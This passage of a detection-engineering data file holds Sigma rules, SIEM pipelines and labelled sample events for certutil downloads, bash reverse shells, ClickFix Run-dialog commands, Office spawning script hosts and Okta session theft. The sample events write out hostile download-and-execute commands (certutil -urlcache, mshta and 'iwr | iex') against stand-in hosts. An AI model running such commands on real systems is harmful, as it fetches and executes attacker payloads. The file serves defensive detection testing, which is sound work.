  {"_expect": false, "_note": "A user inspects a downloaded certificate with certutil -dump", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "CommandLine": "certutil -dump C:\\\\Users\\\\jsmith\\\\Downloads\\\\contoso.cer"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`catching-it-before-deployment`,text:`Catching it before deployment`},title:`Certutil downloads a file`,rule:`title: Certutil downloads a file
tags:
  - attack.command-and-control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains|all:
      - 'urlcache'
      - 'http'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`kusto@microsoft_xdr`,`splunk`,`esql`],events:`[
  {"_expect": true, "_note": "An attacker uses certutil to download a payload to the Public folder", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/payload.exe C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": true, "_note": "An attacker downloads with certutil from PowerShell, writing URLCache in capitals", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe", "CommandLine": "certutil -URLCache -f https://198.51.100.20/update.dat update.dat"},
  {"_expect": false, "_note": "A user inspects a downloaded certificate with certutil -dump", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "CommandLine": "certutil -dump C:\\\\Users\\\\jsmith\\\\Downloads\\\\contoso.cer"}
]
`}],loki:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`mapping-log-sources-to-streams`,text:`Mapping log sources to streams`},title:`Bash reverse shell`,rule:`title: Bash reverse shell
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains: '/dev/tcp/'
  condition: selection
level: high
`,pipelines:[{yaml:`name: Loki streams for Linux
priority: 20
allowed_backends:
  - loki
transformations:
  - id: exec_stream
    type: set_custom_log_source
    selection:
      service_name: tetragon
    rule_conditions:
      - type: logsource
        category: process_creation
  - id: exec_json
    type: set_custom_attribute
    attribute: loki_parser
    value: json
    rule_conditions:
      - type: logsource
        category: process_creation
  - id: exec_fields
    type: field_name_mapping
    mapping:
      CommandLine: process_exec_process_arguments
      Image: process_exec_process_binary
    rule_conditions:
      - type: logsource
        category: process_creation
  - id: sshd_stream
    type: set_custom_log_source
    selection:
      service_name: sshd
    rule_conditions:
      - type: logsource
        service: sshd
`}],filters:[],targets:[`loki`]}],"sign-in-locations":[{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`one-session-on-two-networks`,text:`One session on two networks`},title:`Okta session activity`,rule:`title: Okta session activity
id: 6b0d3c1e-52a7-4f0e-9c48-1d7e5a2f9b36
name: okta_session_activity
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType:
      - user.session.start
      - policy.evaluate_sign_on
      - user.authentication.sso
  filter_no_session:
    authenticationContext.externalSessionId: unknown
  condition: selection and not filter_no_session
level: informational
---
title: User active from several addresses
correlation:
  type: value_count
  rules: [okta_session_activity]
  group-by: [actor.alternateId]
  timespan: 1h
  condition:
    field: client.ipAddress
    gte: 2
level: medium
`,pipelines:[{yaml:`name: Okta in Elastic
priority: 100
transformations:
  - id: okta_ecs
    type: field_name_mapping
    mapping:
      eventType: event.action
      outcome.result: okta.outcome.result
      actor.alternateId: okta.actor.alternate_id
      client.ipAddress: okta.client.ip
      authenticationContext.externalSessionId: okta.authentication_context.external_session_id
      securityContext.asNumber: okta.security_context.as.number
postprocessing:
  - id: okta_data_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-okta.system-*'
`,target:`esql`}],filters:[],targets:[`splunk`,`esql`,`loki@loki_okta_system_log`,`sqlite`],replay:`[
  {"note": "A stolen session cookie opens apps from a hosting provider", "alert": true, "every": "5m", "events": [
    {"eventType": "user.session.start", "actor": {"alternateId": "alice@example.com"}, "authenticationContext": {"externalSessionId": "session-alice-1"}, "client": {"ipAddress": "192.0.2.10"}, "securityContext": {"asNumber": 64496}},
    {"eventType": "user.authentication.sso", "actor": {"alternateId": "alice@example.com"}, "authenticationContext": {"externalSessionId": "session-alice-1"}, "client": {"ipAddress": "203.0.113.45"}, "securityContext": {"asNumber": 64511}}
  ]},
  {"note": "Bob's phone gets six addresses from one carrier", "alert": false, "every": "5m", "events": [
    {"_times": 6, "eventType": "user.authentication.sso", "actor": {"alternateId": "bob@example.com"}, "authenticationContext": {"externalSessionId": "session-bob-1"}, "client": {"ipAddress": "198.51.100.{n}"}, "securityContext": {"asNumber": 64497}}
  ]},
  {"note": "Carol signs in on an office laptop and on her phone", "alert": false, "every": "5m", "events": [
    {"eventType": "user.session.start", "actor": {"alternateId": "carol@example.com"}, "authenticationContext": {"externalSessionId": "session-carol-laptop"}, "client": {"ipAddress": "192.0.2.10"}, "securityContext": {"asNumber": 64496}},
    {"eventType": "user.session.start", "actor": {"alternateId": "carol@example.com"}, "authenticationContext": {"externalSessionId": "session-carol-phone"}, "client": {"ipAddress": "198.51.100.7"}, "securityContext": {"asNumber": 64497}}
  ]}
]
`},{tutorial:!1,exercise:!1,asks:!0,defaulted:!0,fails:[],section:{id:`one-session-on-two-networks`,text:`One session on two networks`},title:`Okta session activity`,rule:`title: Okta session activity
id: 6b0d3c1e-52a7-4f0e-9c48-1d7e5a2f9b36
name: okta_session_activity
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType:
      - user.session.start
      - policy.evaluate_sign_on
      - user.authentication.sso
  filter_no_session:
    authenticationContext.externalSessionId: unknown
  condition: selection and not filter_no_session
level: informational
---
title: Okta session used from two networks
id: e4a1f7d2-0c35-4b8e-a6d9-73f2c8b5e014
correlation:
  type: value_count
  rules: [okta_session_activity]
  group-by: [authenticationContext.externalSessionId]
  timespan: 1h
  condition:
    field: securityContext.asNumber
    gte: 2
level: medium
`,pipelines:[{yaml:`name: Okta in Elastic
priority: 100
transformations:
  - id: okta_ecs
    type: field_name_mapping
    mapping:
      eventType: event.action
      outcome.result: okta.outcome.result
      actor.alternateId: okta.actor.alternate_id
      client.ipAddress: okta.client.ip
      authenticationContext.externalSessionId: okta.authentication_context.external_session_id
      securityContext.asNumber: okta.security_context.as.number
postprocessing:
  - id: okta_data_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-okta.system-*'
`,target:`esql`}],filters:[`title: Company VPN exits
logsource:
  product: okta
  service: okta
filter:
  rules:
    - 6b0d3c1e-52a7-4f0e-9c48-1d7e5a2f9b36 # Okta session activity
  company_vpn:
    securityContext.asNumber: 64500
  condition: not company_vpn
`],targets:[`splunk`,`esql`,`loki@loki_okta_system_log`,`sqlite`],replay:`[
  {"note": "A stolen session cookie opens apps from a hosting provider", "alert": true, "every": "5m", "events": [
    {"eventType": "user.session.start", "actor": {"alternateId": "alice@example.com"}, "authenticationContext": {"externalSessionId": "session-alice-1"}, "client": {"ipAddress": "192.0.2.10"}, "securityContext": {"asNumber": 64496}},
    {"eventType": "user.authentication.sso", "actor": {"alternateId": "alice@example.com"}, "authenticationContext": {"externalSessionId": "session-alice-1"}, "client": {"ipAddress": "203.0.113.45"}, "securityContext": {"asNumber": 64511}}
  ]},
  {"note": "Bob's phone gets six addresses from one carrier", "alert": false, "every": "5m", "events": [
    {"_times": 6, "eventType": "user.authentication.sso", "actor": {"alternateId": "bob@example.com"}, "authenticationContext": {"externalSessionId": "session-bob-1"}, "client": {"ipAddress": "198.51.100.{n}"}, "securityContext": {"asNumber": 64497}}
  ]},
  {"note": "Carol signs in on an office laptop and on her phone", "alert": false, "every": "5m", "events": [
    {"eventType": "user.session.start", "actor": {"alternateId": "carol@example.com"}, "authenticationContext": {"externalSessionId": "session-carol-laptop"}, "client": {"ipAddress": "192.0.2.10"}, "securityContext": {"asNumber": 64496}},
    {"eventType": "user.session.start", "actor": {"alternateId": "carol@example.com"}, "authenticationContext": {"externalSessionId": "session-carol-phone"}, "client": {"ipAddress": "198.51.100.7"}, "securityContext": {"asNumber": 64497}}
  ]},
  {"note": "Dana turns on the company VPN during a session", "alert": false, "every": "5m", "events": [
    {"eventType": "user.session.start", "actor": {"alternateId": "dana@example.com"}, "authenticationContext": {"externalSessionId": "session-dana-1"}, "client": {"ipAddress": "198.51.100.80"}, "securityContext": {"asNumber": 64497}},
    {"eventType": "user.authentication.sso", "actor": {"alternateId": "dana@example.com"}, "authenticationContext": {"externalSessionId": "session-dana-1"}, "client": {"ipAddress": "192.0.2.200"}, "securityContext": {"asNumber": 64500}}
  ]}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`distance-between-sign-ins`,text:`Distance between sign-ins`},title:`Okta sign-ins faster than a plane`,rule:`title: Okta sign-ins faster than a plane
id: 2f8c6a90-b7e3-4d15-8f42-c05d9e1a7b63
logsource:
  product: okta
  service: okta
detection:
  selection:
    eventType: user.session.start
    outcome.result: SUCCESS
  condition: selection
level: low
`,pipelines:[{yaml:`name: Travel speed in Splunk
priority: 100
postprocessing:
  - id: travel
    type: template
    template: |-
      {{ query }}
      | eval user='actor.alternateId', src='client.ipAddress',
          lat='client.geographicalContext.geolocation.lat',
          lon='client.geographicalContext.geolocation.lon'
      | where isnotnull(lat) AND isnotnull(lon)
      | sort 0 user _time
      | streamstats current=f window=1 global=f
          last(lat) AS prev_lat last(lon) AS prev_lon
          last(_time) AS prev_time last(src) AS prev_src by user
      | where src!=prev_src
      | eval rad=pi()/180,
          a=pow(sin((lat-prev_lat)*rad/2), 2)
            + cos(prev_lat*rad)*cos(lat*rad)*pow(sin((lon-prev_lon)*rad/2), 2),
          km=round(2*6371*asin(min(1, sqrt(a)))),
          hours=max((_time-prev_time)/3600, 1/60),
          kmh=round(km/hours)
      | where km>=500 AND kmh>=900
      | table _time user prev_src src km hours kmh
`,target:`splunk`},{yaml:`name: Travel distance in ES|QL
priority: 100
transformations:
  - id: okta_ecs
    type: field_name_mapping
    mapping:
      eventType: event.action
      outcome.result: okta.outcome.result
postprocessing:
  - id: okta_data_stream
    type: replace
    pattern: '^from \\*'
    replacement: 'from logs-okta.system-*'
  - id: travel
    type: template
    template: |-
      {{ query }}
      | where @timestamp >= now() - 1 hour and client.geo.location is not null
      | eval lat = st_y(client.geo.location), lon = st_x(client.geo.location)
      | stats min_lat = min(lat), max_lat = max(lat),
              min_lon = min(lon), max_lon = max(lon),
              addresses = values(okta.client.ip),
              countries = values(client.geo.country_name)
          by okta.actor.alternate_id
      | eval corner_1 = to_geopoint(concat("POINT(", to_string(min_lon), " ", to_string(min_lat), ")")),
             corner_2 = to_geopoint(concat("POINT(", to_string(max_lon), " ", to_string(max_lat), ")"))
      | eval km = round(st_distance(corner_1, corner_2) / 1000)
      | where km >= 1000
      | keep okta.actor.alternate_id, km, addresses, countries
`,target:`esql`}],filters:[],targets:[`splunk`,`esql`]}],"command-line-matching":[{tutorial:!1,exercise:!1,asks:!0,defaulted:!0,fails:[],section:{id:`a-fixed-phrase`,text:`A fixed phrase`},title:`Certutil downloads a file`,rule:`title: Certutil downloads a file
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: '-urlcache -split -f http'
  condition: selection
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker copies the report's certutil command to fetch a payload", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": false, "_note": "An administrator clears the certutil URL cache", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache * delete"},
  {"_expect": false, "_note": "A user inspects a downloaded certificate", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -dump C:\\\\Users\\\\jsmith\\\\Downloads\\\\contoso.cer"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`matching-tokens`,text:`Matching tokens`},title:`Certutil downloads a file`,rule:`title: Certutil downloads a file
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith: '\\certutil.exe'
  selection_flag:
    CommandLine|windash|contains: '-urlcache'
  selection_url:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "An attacker copies the report's certutil command to fetch a payload", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/p.exe C:\\\\Users\\\\Public\\\\p.exe"},
  {"_expect": true, "_note": "The same download with the options reordered and -split dropped", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -f -urlcache https://198.51.100.20/update.dat update.dat"},
  {"_expect": true, "_note": "A download with slash switches, double spaces and a quoted URL", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "\\"C:\\\\Windows\\\\System32\\\\certutil.exe\\" /urlcache  /f  \\"http://203.0.113.7/a.txt\\" a.txt"},
  {"_expect": false, "_note": "An administrator clears the certutil URL cache", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -urlcache * delete"},
  {"_expect": false, "_note": "A user inspects a downloaded certificate", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "CommandLine": "certutil -dump C:\\\\Users\\\\jsmith\\\\Downloads\\\\contoso.cer"}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!0,fails:[],section:{id:`a-rule-that-matches-nothing`,text:`A rule that matches nothing`},title:`Office application spawns script host`,rule:`title: Office application spawns script host
id: 9b2f6c41-3e8d-4a57-b0c9-1d7e5f3a8b20
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage:
      - 'winword.exe'
      - 'excel.exe'
    Image|endswith:
      - '\\wscript.exe'
      - '\\mshta.exe'
      - '\\rundll32.exe'
  condition: selection
falsepositives:
  - Unknown
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A malicious Word document launches mshta to fetch a remote HTA", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Windows\\\\System32\\\\mshta.exe", "CommandLine": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "A malicious Excel workbook runs rundll32 to load a DLL from Public", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\EXCEL.EXE", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "rundll32.exe C:\\\\Users\\\\Public\\\\x.dll,Start"},
  {"_expect": false, "_note": "A user opens display settings, so Explorer starts rundll32", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "A user prints from Word, which starts the splwow64 print helper", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Windows\\\\splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`fixing-the-modifier`,text:`Fixing the modifier`},title:`Office application spawns script host`,rule:`title: Office application spawns script host
id: 9b2f6c41-3e8d-4a57-b0c9-1d7e5f3a8b20
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith:
      - '\\winword.exe'
      - '\\excel.exe'
    Image|endswith:
      - '\\wscript.exe'
      - '\\mshta.exe'
      - '\\rundll32.exe'
  condition: selection
falsepositives:
  - Unknown
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@azure_monitor`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A malicious Word document launches mshta to fetch a remote HTA", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Windows\\\\System32\\\\mshta.exe", "CommandLine": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "A malicious Excel workbook runs rundll32 to load a DLL from Public", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\EXCEL.EXE", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "rundll32.exe C:\\\\Users\\\\Public\\\\x.dll,Start"},
  {"_expect": false, "_note": "A user opens display settings, so Explorer starts rundll32", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "A user prints from Word, which starts the splwow64 print helper", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Windows\\\\splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
`},{tutorial:!1,exercise:!0,asks:!0,defaulted:!1,fails:[],section:{id:`a-rule-that-matches-too-much`,text:`A rule that matches too much`},title:`ClickFix command pasted into Run dialog`,rule:`title: ClickFix command pasted into Run dialog
id: 3e7b9c2d-1a4f-4d6e-8b5c-7f0a2e9d4c18
status: experimental
author: community upload
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\\Explorer\\RunMRU\\'
  selection_cmd:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'cmd'
      - 'curl'
  selection_url:
    Details|contains:
      - 'http://'
      - 'https://'
  condition: 1 of selection_*
falsepositives:
  - Unknown
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql`,`kusto@microsoft_xdr`],events:`[
  {"_expect": true, "_note": "A ClickFix page tricks a user into pasting hidden PowerShell into Run", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1001\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\a", "Details": "powershell -w h -c \\"iwr https://example.net/v.ps1 | iex\\" # I am not a robot - ID 2281\\\\1"},
  {"_expect": true, "_note": "A fake verification page tricks a user into running mshta from Run", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1001\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\b", "Details": "mshta https://example.org/check.hta # Verification ID 4471\\\\1"},
  {"_expect": false, "_note": "An admin types cmd into the Run dialog", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1002\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\c", "Details": "cmd\\\\1"},
  {"_expect": false, "_note": "A user opens the intranet site from the Run dialog", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1003\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\a", "Details": "https://intranet.contoso.com/\\\\1"},
  {"_expect": false, "_note": "The admin types plain powershell into the Run dialog", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1002\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\d", "Details": "powershell\\\\1"},
  {"_expect": false, "_note": "An app installer registers a URL handler that starts cmd", "TargetObject": "HKLM\\\\SOFTWARE\\\\Classes\\\\contoso\\\\shell\\\\open\\\\command\\\\(Default)", "Details": "\\"C:\\\\Windows\\\\System32\\\\cmd.exe\\" /c start \\"\\" \\"C:\\\\Program Files\\\\Contoso\\\\app.exe\\" \\"%1\\""}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!0,fails:[],section:{id:`fixing-the-condition`,text:`Fixing the condition`},title:`ClickFix command pasted into Run dialog`,rule:`title: ClickFix command pasted into Run dialog
id: 3e7b9c2d-1a4f-4d6e-8b5c-7f0a2e9d4c18
status: experimental
author: community upload
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\\Explorer\\RunMRU'
  selection_cmd:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'cmd'
      - 'curl'
  selection_url:
    Details|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
falsepositives:
  - Users pasting a URL into a command they typed themselves
level: high
`,pipelines:[],filters:[],targets:[`splunk`,`esql@ecs_windows`,`kusto@sentinel_asim`,`kusto@microsoft_xdr`,`secops@secops_udm`,`log_scale@crowdstrike_falcon`,`sentinel_one_pq`,`athena`,`sqlite`],events:`[
  {"_expect": true, "_note": "A ClickFix page tricks a user into pasting hidden PowerShell into Run", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1001\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\a", "Details": "powershell -w h -c \\"iwr https://example.net/v.ps1 | iex\\" # I am not a robot - ID 2281\\\\1"},
  {"_expect": true, "_note": "A fake verification page tricks a user into running mshta from Run", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1001\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\b", "Details": "mshta https://example.org/check.hta # Verification ID 4471\\\\1"},
  {"_expect": false, "_note": "An admin types cmd into the Run dialog", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1002\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\c", "Details": "cmd\\\\1"},
  {"_expect": false, "_note": "A user opens the intranet site from the Run dialog", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1003\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\a", "Details": "https://intranet.contoso.com/\\\\1"},
  {"_expect": false, "_note": "The admin types plain powershell into the Run dialog", "TargetObject": "HKU\\\\S-1-5-21-1004336348-1177238915-682003330-1002\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Explorer\\\\RunMRU\\\\d", "Details": "powershell\\\\1"},
  {"_expect": false, "_note": "An app installer registers a URL handler that starts cmd", "TargetObject": "HKLM\\\\SOFTWARE\\\\Classes\\\\contoso\\\\shell\\\\open\\\\command\\\\(Default)", "Details": "\\"C:\\\\Windows\\\\System32\\\\cmd.exe\\" /c start \\"\\" \\"C:\\\\Program Files\\\\Contoso\\\\app.exe\\" \\"%1\\""}
]
`}],crowdstrike:[{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`converting-with-the-falcon-pipeline`,text:`Converting with the Falcon pipeline`},title:`Whoami /all`,rule:`title: Whoami /all
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\whoami.exe'
    - OriginalFileName: 'whoami.exe'
  selection_cli:
    CommandLine|contains|windash: ' -all'
  condition: all of selection_*
level: medium
`,pipelines:[],filters:[],targets:[`log_scale@crowdstrike_falcon`,`log_scale`],events:`[
  {"_expect": true, "_note": "An intruder enumerates its token after landing", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami /all"},
  {"_expect": true, "_note": "The same command with a dash instead of a slash", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami.exe -all"},
  {"_expect": true, "_note": "A copy renamed to svc.exe still carries its original name", "Image": "C:\\\\Users\\\\Public\\\\svc.exe", "OriginalFileName": "whoami.exe", "CommandLine": "svc.exe /all"},
  {"_expect": false, "_note": "A login script that only prints the user name", "Image": "C:\\\\Windows\\\\System32\\\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami"}
]
`},{tutorial:!1,exercise:!1,asks:!0,defaulted:!1,fails:[],section:{id:`paths-that-falcon-does-not-record`,text:`Paths that Falcon does not record`},title:`Office spawning a shell`,rule:`title: Office spawning a shell
logsource:
  product: windows
  category: process_creation
detection:
  parent:
    ParentImage|endswith:
      - '\\winword.exe'
      - '\\excel.exe'
  child:
    Image|endswith:
      - '\\cmd.exe'
      - '\\powershell.exe'
  condition: parent and child
level: high
`,pipelines:[],filters:[],targets:[`log_scale@crowdstrike_falcon`],events:`[
  {"_expect": true, "_note": "A macro in a Word document starts PowerShell", "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE", "Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe"},
  {"_expect": false, "_note": "Explorer starts a shell for a user", "ParentImage": "C:\\\\Windows\\\\explorer.exe", "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe"}
]
`},{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`deploying-as-correlation-rules`,text:`Deploying as correlation rules`},title:`Whoami all`,rule:`title: Whoami all
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\whoami.exe'
    - OriginalFileName: 'whoami.exe'
  selection_cli:
    CommandLine|contains|windash: ' -all'
  condition: all of selection_*
level: medium
`,pipelines:[{yaml:`name: Falcon correlation rule
priority: 100
allowed_backends: [log_scale]
postprocessing:
  - id: correlation_rule_resource
    type: template
    template: |-
      resource "crowdstrike_correlation_rule" "{{ rule.title | lower | replace(' ', '_') }}" {
        name     = "{{ rule.title }}"
        cid      = data.crowdstrike_cid.this.cid
        severity = "{{ rule.level.name | lower if rule.level else 'medium' }}"
        status   = "active"

        search = {
          filter       = <<-EOT
            #repo="base_sensor" {{ query }}
          EOT
          lookback     = "1h15m"
          trigger_mode = "summary"
        }

        schedule = {
          interval = "1h0m"
          start_on = var.rules_start_on
        }

        notifications = [{
          type         = "email"
          is_guardrail = true
          recipients   = ["soc@example.com"]
        }]
      }
`,target:`log_scale`}],filters:[],targets:[`log_scale@crowdstrike_falcon`]}],"edge/cloudflare":[{tutorial:!1,exercise:!1,asks:!1,defaulted:!1,fails:[],section:{id:`the-rule`,text:`The rule`},title:`ARTEX agent fingerprints`,rule:`title: ARTEX agent fingerprints
logsource:
  category: webserver
detection:
  agent:
    cs-user-agent|contains:
      - 'artex-pentest/'
      - 'artex-readonly/'
      - 'ARTEX-worker/'
      - 'spa-api-recon'
  probe:
    cs-uri-stem|contains:
      - 'zzz-nonexistent'
      - 'Notexist-xyz'
  oauth:
    cs-uri-query|contains: 'code=AAAA&state=notvalidb64!!'
  condition: 1 of them
level: high
`,pipelines:[{yaml:`name: Cloudflare Logpush
allowed_backends: [splunk, athena, esql]
priority: 100
transformations:
  - id: logpush_fields
    type: field_name_mapping
    mapping:
      c-ip: ClientIP
      cs-user-agent: ClientRequestUserAgent
      cs-uri-stem: ClientRequestPath
      cs-uri-query: ClientRequestQuery
      cs-method: ClientRequestMethod
      cs-host: ClientRequestHost
      sc-status: EdgeResponseStatus
`},{yaml:`name: Logpush in Splunk
priority: 101
transformations:
  - id: logpush_sourcetype
    type: add_condition
    conditions:
      sourcetype: cloudflare:json
`,target:`splunk`},{yaml:`name: Logpush in Athena
priority: 101
postprocessing:
  - id: logpush_table
    type: replace
    pattern: '<TABLE>'
    replacement: cloudflare_logs.http_requests
`,target:`athena`}],filters:[],targets:[`splunk`,`athena`,`esql`,`cloudflare`],events:`[
  {"_expect": true, "_note": "An ARTEX agent calls the users API with its pentest user agent", "ClientRequestUserAgent": "artex-pentest/0.4", "ClientRequestPath": "/api/v1/users", "ClientRequestQuery": "", "ClientIP": "203.0.113.50"},
  {"_expect": true, "_note": "An ARTEX worker hits the login page with an uppercase user agent", "ClientRequestUserAgent": "ARTEX-Worker/1.2", "ClientRequestPath": "/login", "ClientRequestQuery": "", "ClientIP": "203.0.113.51"},
  {"_expect": true, "_note": "An agent behind a browser user agent requests a nonexistent probe path", "ClientRequestUserAgent": "Mozilla/5.0 (X11; Linux x86_64)", "ClientRequestPath": "/zzz-nonexistent-4f2a", "ClientRequestQuery": "", "ClientIP": "203.0.113.52"},
  {"_expect": true, "_note": "An agent sends a malformed OAuth callback to test error handling", "ClientRequestUserAgent": "Mozilla/5.0 (X11; Linux x86_64)", "ClientRequestPath": "/oauth/callback", "ClientRequestQuery": "code=AAAA&state=notvalidb64!!", "ClientIP": "203.0.113.53"},
  {"_expect": false, "_note": "A customer browses the team pricing page in a normal browser", "ClientRequestUserAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36", "ClientRequestPath": "/pricing", "ClientRequestQuery": "plan=team", "ClientIP": "198.51.100.7"}
]
